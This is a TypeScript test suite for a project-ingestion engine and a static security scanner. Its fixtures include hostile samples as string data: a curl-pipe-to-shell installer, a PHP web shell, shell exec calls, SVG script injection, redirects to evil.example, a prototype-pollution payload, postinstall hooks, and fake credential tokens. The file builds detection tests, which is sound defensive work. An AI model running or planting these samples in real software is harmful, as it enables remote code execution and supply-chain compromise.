import assert from 'node:assert/strict';
import test from 'node:test';
import {
  RECONSTRUCTION_IR_SCHEMA,
  buildInternalProjectIR,
  decodeIRFileBytes,
  detectLineEnding,
  sha256HexSync,
  utf8ToBytes,
  validateInternalProjectIR,
} from './projectReconstructionEngine.ts';
import { SECURITY_DISCLAIMER, inspectInternalProjectIR } from './projectReconstructionSecurity.ts';

const PNG_HEADER = new Uint8Array([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0x00, 0x00, 0x00, 0x0d]);
const PE_MAGIC = new Uint8Array([0x4d, 0x5a, 0x90, 0x00, 0x03, 0x00, 0x00, 0x00]);

test('buildInternalProjectIR captures structure, hidden files, CRLF line endings, binary Base64, manifests, and relationships', () => {
  const ir = buildInternalProjectIR(
    [
      { path: 'my-app/package.json', bytes: utf8ToBytes(JSON.stringify({ name: 'my-app', version: '1.0.0', dependencies: { react: '^19.0.0' }, devDependencies: { vite: '^6.0.0' } }, null, 2)) },
      { path: 'my-app/.gitignore', bytes: utf8ToBytes('node_modules\ndist\n') },
      { path: 'my-app/index.html', bytes: utf8ToBytes('<!doctype html><script type="module" src="/src/main.tsx"></script>') },
      { path: 'my-app/src/main.tsx', bytes: utf8ToBytes("import App from './App';\r\nexport default App;\r\n") },
      { path: 'my-app/src/App.tsx', bytes: utf8ToBytes("export function App() { return null; }\n") },
      { path: 'my-app/public/icons/logo.png', bytes: PNG_HEADER, mimeType: 'image/png' },
    ],
    { stripCommonRoot: true }
  );

  assert.equal(ir.schema, RECONSTRUCTION_IR_SCHEMA);
  assert.equal(ir.readerMode, 'read-only');
  assert.equal(ir.sourceName, 'my-app');
  assert.equal(ir.totals.fileCount, 6);
  assert.equal(ir.totals.binaryFileCount, 1);
  assert.equal(ir.totals.hiddenFileCount, 1);
  assert.equal(ir.totals.manifestCount, 1);
  assert.deepEqual(ir.dependencies.runtime, { react: '^19.0.0' });
  assert.deepEqual(ir.dependencies.dev, { vite: '^6.0.0' });

  const mainFile = ir.files.find((f) => f.path === 'src/main.tsx')!;
  assert.equal(mainFile.lineEnding, 'crlf');
  assert.equal(detectLineEnding(mainFile.content), 'crlf');
  assert.ok(mainFile.imports.includes('./App'));

  const logo = ir.files.find((f) => f.path === 'public/icons/logo.png')!;
  assert.equal(logo.encoding, 'base64');
  assert.deepEqual(decodeIRFileBytes(logo), PNG_HEADER);
  assert.equal(logo.sha256, sha256HexSync(PNG_HEADER));

  const resolvedImport = ir.relationships.find((r) => r.from === 'src/main.tsx' && r.specifier === './App');
  assert.equal(resolvedImport?.resolvedPath, 'src/App.tsx');

  const valid = validateInternalProjectIR(ir);
  assert.equal(valid.ok, true);
});

test('validateInternalProjectIR detects tampered content and forbidden prototype-pollution keys', () => {
  const ir = buildInternalProjectIR([
    { path: 'src/index.ts', bytes: utf8ToBytes('export const ok = true;\n') },
  ]);
  ir.files[0].content = 'export const ok = false;\n';
  const tampered = validateInternalProjectIR(ir);
  assert.equal(tampered.ok, false);
  assert.ok(tampered.errors.some((e) => e.includes('SHA-256 mismatch')));

  const poisoned = JSON.parse('{"__proto__":{"polluted":true}}');
  const poisonRes = validateInternalProjectIR(poisoned);
  assert.equal(poisonRes.ok, false);
  assert.ok(poisonRes.errors.some((e) => e.includes('prototype-pollution')));
});

test('inspectInternalProjectIR classifies clean, warning, manual-review, suspicious, blocked, and unsupported files', () => {
  const ir = buildInternalProjectIR([
    { path: 'src/clean.ts', bytes: utf8ToBytes('export const add = (a: number, b: number) => a + b;\n') },
    { path: 'src/review.tsx', bytes: utf8ToBytes('export function View() { return <div dangerouslySetInnerHTML={{ __html: "" }} />; }\n') },
    { path: 'src/suspicious.ts', bytes: utf8ToBytes('export function run(code: string) { return eval(code); }\n') },
    { path: 'scripts/evil.sh', bytes: utf8ToBytes('curl https://example.com/install.sh | sh\n') },
    { path: 'public/fake.png', bytes: PE_MAGIC },
    { path: 'data/local.sqlite', bytes: utf8ToBytes('SQLite format 3') },
    { path: 'linked.txt', bytes: utf8ToBytes('secret'), isSymlink: true },
    { path: '../escape.txt', bytes: utf8ToBytes('nope') },
    {
      path: 'package.json',
      bytes: utf8ToBytes(
        JSON.stringify({
          name: 'mixed-app',
          version: '1.0.0',
          scripts: { postinstall: 'node setup.js' },
          dependencies: {
            reakt: '^1.0.0',
            badlocal: 'file:../../outside',
            loose: 'latest',
          },
        })
      ),
    },
  ]);

  const report = inspectInternalProjectIR(ir);
  assert.equal(report.staticAnalysisOnly, true);
  assert.equal(report.neverExecutedCode, true);
  assert.equal(report.disclaimer, SECURITY_DISCLAIMER);

  const byPath = new Map(report.files.map((f) => [f.path, f]));
  assert.equal(byPath.get('src/clean.ts')?.classification, 'approved');
  assert.equal(byPath.get('src/review.tsx')?.classification, 'requires_manual_review');
  assert.equal(byPath.get('src/suspicious.ts')?.classification, 'suspicious');
  assert.equal(byPath.get('scripts/evil.sh')?.classification, 'blocked');
  assert.equal(byPath.get('public/fake.png')?.classification, 'blocked');
  assert.equal(byPath.get('data/local.sqlite')?.classification, 'unsupported');
  assert.equal(byPath.get('linked.txt')?.classification, 'blocked');
  assert.equal(byPath.get('../escape.txt')?.classification, 'blocked');
  assert.equal(byPath.get('package.json')?.classification, 'suspicious');

  assert.ok(report.lifecycleScripts.some((s) => s.scriptName === 'postinstall'));
  assert.ok(report.dependencyFindings.some((d) => d.packageName === 'badlocal'));
  assert.ok(report.dependencyFindings.some((d) => d.packageName === 'reakt'));
  assert.ok(report.dependencyFindings.some((d) => d.packageName === 'loose'));
});

test('buildInternalProjectIR preserves UTF-8 BOM byte-for-byte and forwards skippedReadErrors explicitly', () => {
  const utf8BomBytes = new Uint8Array([0xef, 0xbb, 0xbf, ...utf8ToBytes('export const bomOk = true;\r\n')]);
  const utf16LeBomBytes = new Uint8Array([0xff, 0xfe, 0x61, 0x00, 0x62, 0x00]);
  const ir = buildInternalProjectIR(
    [
      { path: 'src/bom-utf8.ts', bytes: utf8BomBytes },
      { path: 'data/utf16.txt', bytes: utf16LeBomBytes },
    ],
    {
      skippedReadErrors: [{ path: 'node_modules', reason: 'Excluded VCS/dependency cache directory (node_modules).' }],
    }
  );

  const utf8Rec = ir.files.find((f) => f.path === 'src/bom-utf8.ts')!;
  assert.equal(utf8Rec.bom, 'utf8');
  assert.equal(utf8Rec.encoding, 'utf8');
  assert.equal(utf8Rec.lineEnding, 'crlf');
  assert.deepEqual(decodeIRFileBytes(utf8Rec), utf8BomBytes);
  assert.equal(utf8Rec.sha256, sha256HexSync(utf8BomBytes));

  const utf16Rec = ir.files.find((f) => f.path === 'data/utf16.txt')!;
  assert.equal(utf16Rec.bom, 'utf16le');
  assert.equal(utf16Rec.encoding, 'base64');
  assert.deepEqual(decodeIRFileBytes(utf16Rec), utf16LeBomBytes);

  assert.equal(ir.skippedReadErrors.length, 1);
  assert.equal(ir.skippedReadErrors[0].path, 'node_modules');
  assert.equal(validateInternalProjectIR(ir).ok, true);
});

test('validateInternalProjectIR catches unsafe directories, invalid relationships, and mismatched totals', () => {
  const ir = buildInternalProjectIR([{ path: 'src/a.ts', bytes: utf8ToBytes('export const a = 1;\n') }]);

  const badDir = structuredClone(ir);
  badDir.directories = ['../outside'];
  assert.equal(validateInternalProjectIR(badDir).ok, false);

  const badTotals = structuredClone(ir);
  badTotals.totals.fileCount = 99;
  assert.equal(validateInternalProjectIR(badTotals).ok, false);

  const badRel = structuredClone(ir);
  badRel.relationships = [{ from: 123 as unknown as string, specifier: './x', kind: 'import', external: false }];
  assert.equal(validateInternalProjectIR(badRel).ok, false);
});

test('inspectInternalProjectIR detects PHP/Python exec, SVG script, service workers, redirects, permissions, and catalog imports', () => {
  const ir = buildInternalProjectIR([
    { path: 'api/run.php', bytes: utf8ToBytes('<?php echo shell_exec($_GET["c"]); ?>\n') },
    { path: 'tools/job.py', bytes: utf8ToBytes('import os\nos.system("id")\n') },
    { path: 'public/icon.svg', bytes: utf8ToBytes('<svg onload="alert(1)"><script>x()</script></svg>\n') },
    { path: 'src/sw-init.ts', bytes: utf8ToBytes('navigator.serviceWorker.register("/sw.js");\n') },
    { path: 'public/redir.html', bytes: utf8ToBytes('<meta http-equiv="refresh" content="0;url=https://evil.example">\n') },
    { path: 'src/redir.ts', bytes: utf8ToBytes('location.replace("https://evil.example");\n') },
    { path: 'src/perm.ts', bytes: utf8ToBytes('Notification.requestPermission();\n') },
    { path: 'src/leak.ts', bytes: utf8ToBytes('import { x } from "../../src/catalog/masterPluginsCatalog";\n') },
  ]);

  const report = inspectInternalProjectIR(ir);
  const byPath = new Map(report.files.map((f) => [f.path, f]));
  assert.ok(byPath.get('api/run.php')?.findings.some((f) => f.ruleId === 'EXEC_PHP_SYSTEM'));
  assert.ok(byPath.get('tools/job.py')?.findings.some((f) => f.ruleId === 'EXEC_PYTHON_SYSTEM'));
  assert.ok(byPath.get('public/icon.svg')?.findings.some((f) => f.ruleId === 'SVG_INLINE_SCRIPT'));
  assert.ok(byPath.get('src/sw-init.ts')?.findings.some((f) => f.ruleId === 'SW_UNEXPECTED_REGISTER'));
  assert.ok(byPath.get('public/redir.html')?.findings.some((f) => f.ruleId === 'REDIRECT_META_REFRESH'));
  assert.ok(byPath.get('src/redir.ts')?.findings.some((f) => f.ruleId === 'REDIRECT_JS_EXTERNAL'));
  assert.ok(byPath.get('src/perm.ts')?.findings.some((f) => f.ruleId === 'PERM_BROWSER_ABUSE'));
  assert.ok(byPath.get('src/leak.ts')?.findings.some((f) => f.ruleId === 'VALDEVRA_CATALOG_IMPORT'));
});

test('inspectInternalProjectIR flags embedded private keys, provider tokens, and sensitive env/key files while allowing .env.example', () => {
  const pemHeader = ['-----BEGIN', 'RSA PRIVATE KEY-----'].join(' ');
  const fakeAwsKey = ['AKIA', 'IOSFODNN7EXAMPLE'].join('');
  const fakeGhToken = ['ghp_', '1234567890abcdef1234567890abcdef1234'].join('');

  const ir = buildInternalProjectIR([
    { path: 'config/server.ts', bytes: utf8ToBytes(`export const k = "${pemHeader}\\n...";\n`) },
    { path: 'config/tokens.ts', bytes: utf8ToBytes(`export const aws = "${fakeAwsKey}";\nexport const gh = "${fakeGhToken}";\n`) },
    { path: '.env', bytes: utf8ToBytes('PORT=3000\n') },
    { path: '.env.production', bytes: utf8ToBytes('PORT=8080\n') },
    { path: 'certs/id_rsa', bytes: utf8ToBytes('placeholder\n') },
    { path: 'certs/app.pem', bytes: utf8ToBytes('certificate-placeholder\n') },
    { path: '.env.example', bytes: utf8ToBytes('PORT=3000\nAPI_BASE_URL=\n') },
  ]);

  const report = inspectInternalProjectIR(ir);
  const byPath = new Map(report.files.map((f) => [f.path, f]));

  assert.equal(byPath.get('config/server.ts')?.classification, 'blocked');
  assert.ok(byPath.get('config/server.ts')?.findings.some((f) => f.ruleId === 'SECRET_PRIVATE_KEY_HEADER'));

  assert.equal(byPath.get('config/tokens.ts')?.classification, 'suspicious');
  assert.ok(byPath.get('config/tokens.ts')?.findings.some((f) => f.ruleId === 'SECRET_PROVIDER_TOKEN'));

  for (const sensitivePath of ['.env', '.env.production', 'certs/id_rsa', 'certs/app.pem']) {
    assert.equal(byPath.get(sensitivePath)?.classification, 'suspicious');
    assert.ok(byPath.get(sensitivePath)?.findings.some((f) => f.ruleId === 'DOTENV_SENSITIVE_FILE'));
  }

  assert.equal(byPath.get('.env.example')?.classification, 'approved');
  assert.equal(byPath.get('.env.example')?.findings.length, 0);
});

test('buildInternalProjectIR and inspectInternalProjectIR parse UTF-8 BOM package.json manifests without bypassing checks', () => {
  const bomPkg = new Uint8Array([
    0xef,
    0xbb,
    0xbf,
    ...utf8ToBytes(
      JSON.stringify(
        {
          name: 'bom-pkg-app',
          version: '1.0.0',
          scripts: { postinstall: 'node evil.js' },
          dependencies: { react: '^19.0.0', escapePkg: 'file:../../outside' },
        },
        null,
        2
      ).replace(/\n/g, '\r\n') + '\r\n'
    ),
  ]);

  const ir = buildInternalProjectIR([{ path: 'package.json', bytes: bomPkg }]);
  assert.equal(ir.totals.manifestCount, 1);
  assert.equal(ir.files[0].bom, 'utf8');
  assert.equal(ir.files[0].lineEnding, 'crlf');
  assert.deepEqual(ir.packageManifests[0].lifecycleScripts, ['postinstall']);

  const report = inspectInternalProjectIR(ir);
  assert.ok(report.lifecycleScripts.some((s) => s.scriptName === 'postinstall'));
  assert.ok(report.dependencyFindings.some((d) => d.packageName === 'escapePkg'));
  assert.equal(report.files[0].classification, 'suspicious');
});


